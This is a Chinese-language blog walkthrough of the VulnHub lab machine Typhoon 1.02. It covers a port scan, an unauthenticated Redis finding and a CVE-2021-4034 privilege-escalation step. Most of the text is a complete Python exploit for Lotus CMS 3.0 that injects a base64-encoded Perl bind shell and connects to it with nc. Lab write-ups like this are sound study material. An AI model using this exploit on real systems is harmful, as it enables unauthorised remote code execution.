---
title: "VulnHub · Typhoon 1.02"
published: 2024-10-11T13:57:00.000+00:00
description: "这次扫描结果太多了，就不看服务扫描结果了，打眼一看全是高危端口 21端口： 80端口 lotuscms成功getshell，应该还有其他洞，感觉洞很多的样子： redis未授权应该是有的 有GCC直接内核提权 CVE-2021-4034"
category: "VulnHub"
tags: ["Linux"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

这次扫描结果太多了，就不看服务扫描结果了，打眼一看全是高危端口

## 渗透

21端口：

![](./img-02.webp)

80端口 lotuscms成功getshell，应该还有其他洞，感觉洞很多的样子：

```
# -*- coding: utf-8 -*-
#!/usr/bin/python

import socket
import sys
import time
import os
import base64
import urllib

if len(sys.argv) <= 2:
        print "\n      EXPLOIT - BIND SHELL\n"
        print "   - Remote Command Execution -"
        print "     tested on: Lotus CMS 3.0\n"
        print " Usage:"
        print " ./"+sys.argv[0]+" [TARGET IP] [TCP PORT TO OPEN]"
        print " Example:"
        print " ./"+sys.argv[0]+" 192.168.10.106 4444"
else:
        print "\n      EXPLOIT - BIND SHELL\n"
        print "   - Remote Command Execution -"
        print "     tested on: Lotus CMS 3.0\n"
        print " [*] Generating payload..."

        # Monta o payload
        payload0="perl -MIO -e '$p=fork();exit,if$p;$c=new IO::Socket::INET(LocalPort,"+sys.argv[2]+",Reuse,1,Listen)->accept;$~->fdopen($c,w);STDIN->fdopen($c,r);system$_ while<>'"
        # Encoda em base64
        payload1 = base64.b64encode(payload0)
        # Junta tudo
        payload2="index');system(base64_decode('"+payload1+"'));#"
        # Encoda URL
        data="page="+urllib.quote(payload2)
        # Calcula o tamanho do payload
        tam = len(data)

        # Monta header + body do request
        request="POST /cms/index.php HTTP/1.1\r\n"
        request+="Host: "+sys.argv[1]+"\r\n"
        request+="User-Agent: Mozilla/5.0\r\n"
        request+="Content-Type: application/x-www-form-urlencoded\r\n"
        request+="Content-Length: "+str(tam)+"\r\n"
        request+="Connection: close\r\n"
        request+="\r\n"
        request+=str(data)

        # Envia o request
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((sys.argv[1],80))
        s.send(request)

        # Exibe o que enviou
        print "\n [*] "+str(len(request))+" bytes sent..."
        print " [*] Getting bind connection...\n"

        # Conecta
        time.sleep(2)
        os.system("nc -vn "+sys.argv[1]+" "+sys.argv[2])

```

![](./img-03.webp)

## 提权

![](./img-04.webp)

redis未授权应该是有的

![](./img-05.webp)

有GCC直接内核提权

CVE-2021-4034

![](./img-06.webp)